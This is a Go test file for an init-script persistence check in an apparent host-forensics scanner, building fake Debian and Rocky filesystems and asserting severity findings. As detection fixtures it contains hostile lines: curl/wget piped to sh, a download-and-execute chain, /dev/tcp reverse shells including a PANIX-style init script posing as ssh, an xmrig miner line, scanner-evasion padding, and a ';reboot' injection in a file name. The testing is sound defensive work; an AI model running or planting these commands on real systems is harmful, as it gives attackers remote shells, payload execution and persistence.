package initscripts

import (
	"crypto/md5"
	"encoding/hex"
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

func read(t *testing.T, name string) string {
	b, err := os.ReadFile("testdata/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// debianFS is a Debian-like layout: packaged init scripts are conffiles.
func debianFS(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	hw := read(t, "hwclock.sh")
	fs.File("/etc/init.d/hwclock.sh", hw, 0o755)
	fs.OwnedEntry(pkgdb.File{Listed: "/etc/init.d/hwclock.sh", Pkg: "util-linux-extra", Algo: "md5", Digest: md5hex(hw), Conffile: true})
	fs.Symlink("../init.d/hwclock.sh", "/etc/rc0.d/K01hwclock.sh")
	fs.Symlink("../init.d/hwclock.sh", "/etc/rc6.d/K01hwclock.sh")
	fs.File("/etc/init.d/.depend.start", "TARGETS = hwclock.sh\n", 0o644)
	return fs
}

// rockyFS is a Rocky-like layout: rc.local owned by systemd, links via
// /etc/rc.d.
func rockyFS(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/etc/rc.d/rc.local", read(t, "rocky-rc.local"), 0o644).Owned("/etc/rc.d/rc.local", "systemd", "")
	fs.Symlink("rc.d/rc.local", "/etc/rc.local")
	fs.Mkdir("/etc/rc.d/init.d")
	fs.Symlink("rc.d/init.d", "/etc/init.d")
	return fs
}

func TestCleanDefaults(t *testing.T) {
	for name, fs := range map[string]*checktest.FS{"debian": debianFS(t), "rocky": rockyFS(t)} {
		got := checktest.Run(t, Check{}, fs.Context())
		if len(got) > 0 {
			t.Errorf("%s: want no findings, got:\n%s", name, checktest.Dump(got))
		}
	}
}

func TestRcLocalThroughPackagedLink(t *testing.T) {
	// RHEL: /etc/rc.local is a packaged link (no digest) to the packaged
	// /etc/rc.d/rc.local. Writing through the link changes the target.
	fs := rockyFS(t)
	fs.Owned("/etc/rc.local", "systemd", "-")
	fs.File("/etc/rc.d/rc.local", "#!/bin/sh\n/usr/local/bin/agent &\nexit 0\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/etc/rc.local")
	if len(got) != 1 {
		t.Errorf("want one finding:\n%s", checktest.Dump(got))
	}
}

func TestDefaultRcLocalUnowned(t *testing.T) {
	// The RHEL default rc.local, even unowned and executable, does nothing
	// worth reporting.
	fs := checktest.NewFS(t)
	fs.File("/etc/rc.d/rc.local", read(t, "rocky-rc.local"), 0o755)
	fs.File("/etc/rc.local", "#!/bin/sh -e\n# rc.local\n\nexit 0\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) > 0 {
		t.Errorf("want no findings:\n%s", checktest.Dump(got))
	}
}

func TestRcLocal(t *testing.T) {
	cases := []struct {
		name string
		body string
		mode os.FileMode
		want check.Severity
	}{
		{"admin commands", "#!/bin/sh\niptables-restore < /etc/iptables.rules\nexit 0\n", 0o755, check.Review},
		{"not executable", "#!/bin/sh\niptables-restore < /etc/iptables.rules\n", 0o644, check.Info},
		{"download", "#!/bin/sh\ncurl -s http://198.51.100.7/a | sh\nexit 0\n", 0o755, check.Suspicious},
		{"download not executable", "#!/bin/sh\nwget -qO- http://x/a | bash\n", 0o644, check.Suspicious},
		{"weak", "#!/bin/sh\nnohup /usr/local/bin/agent &\nexit 0\n", 0o755, check.Review},
		{"reverse shell", "#!/bin/bash\n(bash -i >& /dev/tcp/10.1.1.1/443 0>&1) &\n", 0o755, check.Suspicious},
		{"binary", "\x7fELF\x02\x01", 0o755, check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/etc/rc.local", c.body, c.mode)
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, c.want, "/etc/rc.local")
			if len(got) != 1 {
				t.Errorf("want one finding:\n%s", checktest.Dump(got))
			}
			if f.Verify == "" || f.Benign == "" || f.Fingerprint == "" {
				t.Errorf("incomplete: %+v", f)
			}
		})
	}
}

func TestRcLocalRedacted(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/rc.local", "#!/bin/sh\nmysql -uroot -pTopSecret -e 'select 1'\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/etc/rc.local")
	if strings.Contains(f.Evidence["first_command"], "TopSecret") {
		t.Errorf("password in evidence: %q", f.Evidence["first_command"])
	}
}

func TestInitScripts(t *testing.T) {
	fs := debianFS(t)
	hw := read(t, "hwclock.sh")
	// Unowned script.
	fs.File("/etc/init.d/vendor-agent", "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: vendor-agent\n### END INIT INFO\n/opt/vendor/agent start\n", 0o755)
	fs.Symlink("../init.d/vendor-agent", "/etc/rc2.d/S01vendor-agent")
	// Unowned script with a strong hit.
	fs.File("/etc/init.d/networking-helper", "#!/bin/sh\nwget -q http://203.0.113.9/x -O /tmp/x; chmod +x /tmp/x; /tmp/x &\n", 0o755)
	// Packaged conffile edited with a miner.
	fs.File("/etc/init.d/ssh", hw+"\n/usr/lib/.x/xmrig --donate-level 1 &\n", 0o755)
	fs.OwnedEntry(pkgdb.File{Listed: "/etc/init.d/ssh", Pkg: "openssh-server", Algo: "md5", Digest: md5hex(hw), Conffile: true})
	// Packaged conffile edited harmlessly.
	fs.File("/etc/init.d/cron", hw+"\n# local tweak\nulimit -n 4096\n", 0o755)
	fs.OwnedEntry(pkgdb.File{Listed: "/etc/init.d/cron", Pkg: "cron", Algo: "md5", Digest: md5hex(hw), Conffile: true})
	// Packaged non-conffile changed.
	fs.File("/etc/init.d/functions", "x", 0o644) // skipped helper name
	fs.File("/etc/init.d/netfs", hw+"echo changed\n", 0o755)
	fs.Owned("/etc/init.d/netfs", "initscripts", md5hex(hw))
	// Backup leftovers are not run.
	fs.File("/etc/init.d/nginx.dpkg-old", "curl http://x | sh\n", 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/etc/init.d/vendor-agent")
	checktest.Want(t, got, check.Suspicious, "/etc/init.d/networking-helper")
	checktest.Want(t, got, check.Suspicious, "/etc/init.d/ssh")
	checktest.Want(t, got, check.Info, "/etc/init.d/cron")
	f := checktest.Want(t, got, check.Review, "/etc/init.d/netfs")
	if !strings.Contains(f.Verify, "dpkg --verify initscripts") {
		t.Errorf("verify %q", f.Verify)
	}
	for _, s := range []string{"hwclock", "functions", "dpkg-old", "rc2.d", "depend"} {
		if len(checktest.Find(got, s)) > 0 {
			t.Errorf("unexpected finding about %s:\n%s", s, checktest.Dump(got))
		}
	}
	if len(got) != 5 {
		t.Errorf("want 5 findings:\n%s", checktest.Dump(got))
	}
}

func TestRunlevelLinkOutside(t *testing.T) {
	fs := rockyFS(t)
	fs.File("/usr/local/bin/boot.sh", "#!/bin/sh\necho hi\n", 0o755)
	fs.Symlink("/usr/local/bin/boot.sh", "/etc/rc.d/rc3.d/S99boot")
	fs.File("/dev/shm/.k/k", "#!/bin/sh\n", 0o755)
	fs.Symlink("/dev/shm/.k/k", "/etc/rc.d/rc5.d/S99k")
	fs.Symlink("/nonexistent", "/etc/rc.d/rc5.d/S98gone")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/etc/rc.d/rc3.d/S99boot")
	checktest.Want(t, got, check.Suspicious, "/etc/rc.d/rc5.d/S99k")
	if len(got) != 2 {
		t.Errorf("want 2 findings:\n%s", checktest.Dump(got))
	}
}

func TestNoPackageDB(t *testing.T) {
	fs := debianFS(t).NoPackageDB()
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
	for _, f := range got {
		if strings.Contains(f.Title, "package") {
			t.Errorf("claims package state: %q", f.Title)
		}
	}
	checktest.Want(t, got, check.Info, "/etc/init.d/hwclock.sh")
}

func md5hex(s string) string {
	sum := md5.Sum([]byte(s))
	return hex.EncodeToString(sum[:])
}

// Traces written by the PANIX toolkit and evasions of line-based scanning.
func TestPanixAndEvasions(t *testing.T) {
	panixInitd := "#! /bin/sh\n### BEGIN INIT INFO\n# Provides:             ssh sshd\n# Required-Start:       $remote_fs $syslog $network\n" +
		"# Default-Start:        2 3 4 5\n# Short-Description:    OpenBSD Secure Shell server\n### END INIT INFO\n\n" +
		"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'\n"
	cases := []struct {
		name, path, body string
		mode             os.FileMode
		want             check.Severity
	}{
		{"PANIX init.d", "/etc/init.d/ssh-procps", panixInitd, 0o755, check.Suspicious},
		{"PANIX rc.local", "/etc/rc.local", "#!/bin/bash\n/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\n", 0o755, check.Suspicious},
		{"continued line", "/etc/rc.local", "#!/bin/sh\r\ncurl -s http://x/a \\\r\n | sh\r\nexit 0\r\n", 0o755, check.Suspicious},
		{"padded rc.local", "/etc/rc.local", "#!/bin/sh\n" + strings.Repeat("# padding line padding line padding line\n", 40000) + "wget -qO- http://x/a | sh\n", 0o755, check.Suspicious},
		{"plain command", "/etc/rc.local", "#!/bin/sh -e\n\n/usr/local/bin/agent --daemon\nexit 0\n", 0o755, check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := debianFS(t)
			fs.File(c.path, c.body, c.mode)
			checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), c.want, c.path)
		})
	}
}

// The init script name goes into a shell command; it must be quoted.
func TestVerifyQuoted(t *testing.T) {
	fs := debianFS(t)
	fs.File("/etc/init.d/x;reboot", "#!/bin/sh\n/usr/bin/true\n", 0o755)
	f := checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "/etc/init.d/x;reboot")
	if strings.Contains(f.Verify, "*x;reboot") {
		t.Errorf("verify not quoted: %q", f.Verify)
	}
}

func TestTooLarge(t *testing.T) {
	if testing.Short() {
		t.Skip("writes a 16 MiB file")
	}
	fs := debianFS(t)
	fs.File("/etc/rc.local", "#!/bin/sh\n"+strings.Repeat("#", maxScript), 0o755)
	checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "/etc/rc.local")
}

func TestScanBudget(t *testing.T) {
	fs := debianFS(t)
	fs.File("/etc/init.d/padded", "#!/bin/sh\n"+strings.Repeat("echo padding padding padding padding padding\n", 30000), 0o755)
	f := checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "/etc/init.d/padded")
	if !strings.Contains(f.Title, "large") {
		t.Errorf("title %q", f.Title)
	}
}

const (
	umaInit     = "/etc/init.d/unified-monitoring-agent"
	umaTemplate = "/opt/unified-monitoring-agent/etc/init.d/unified-monitoring-agent"
)

// Oracle Cloud's unified-monitoring-agent postinst copies its init script
// from the package's own files to /etc/init.d, so no package lists it
// there. It is Info only while it is an exact copy of the unchanged
// packaged template and the package is installed.
func TestVendorCopiedInitScript(t *testing.T) {
	uma := read(t, "unified-monitoring-agent")
	cases := []struct {
		name    string
		owned   bool
		tmplMD5 string
		copy    string
		mode    os.FileMode
		want    check.Severity
	}{
		{"exact copy, package installed", true, "", uma, 0o755, check.Info},
		{"package not installed", false, "", uma, 0o755, check.Review},
		{"template changed after install", true, md5hex("other"), uma, 0o755, check.Review},
		{"copy with an extra command", true, "", uma + "/usr/local/lib/upd &\n", 0o755, check.Review},
		{"copy with a malicious line", true, "", uma + "wget -q http://203.0.113.9/x -O /tmp/x; chmod +x /tmp/x; /tmp/x &\n", 0o755, check.Suspicious},
		{"group-writable copy", true, "", uma, 0o775, check.Review},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := debianFS(t)
			fs.File(umaTemplate, uma, 0o755)
			if tc.owned {
				fs.Owned(umaTemplate, "unified-monitoring-agent", tc.tmplMD5)
			}
			fs.File(umaInit, tc.copy, tc.mode)
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, tc.want, umaInit)
			isVendor := f.Evidence["vendor"] != ""
			if isVendor != (tc.want == check.Info) {
				t.Errorf("evidence %v", f.Evidence)
			}
			if isVendor && (f.Evidence["package"] != "unified-monitoring-agent" || f.Evidence["copy_of"] != umaTemplate) {
				t.Errorf("evidence %v", f.Evidence)
			}
		})
	}
}

// Another init script with the vendor's content is not excused: the rule
// is per exact path.
func TestVendorInitScriptExactPath(t *testing.T) {
	uma := read(t, "unified-monitoring-agent")
	fs := debianFS(t)
	fs.File(umaTemplate, uma, 0o755).Owned(umaTemplate, "unified-monitoring-agent", "")
	fs.File("/etc/init.d/unified-monitoring-agentd", uma, 0o755)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/etc/init.d/unified-monitoring-agentd")
}
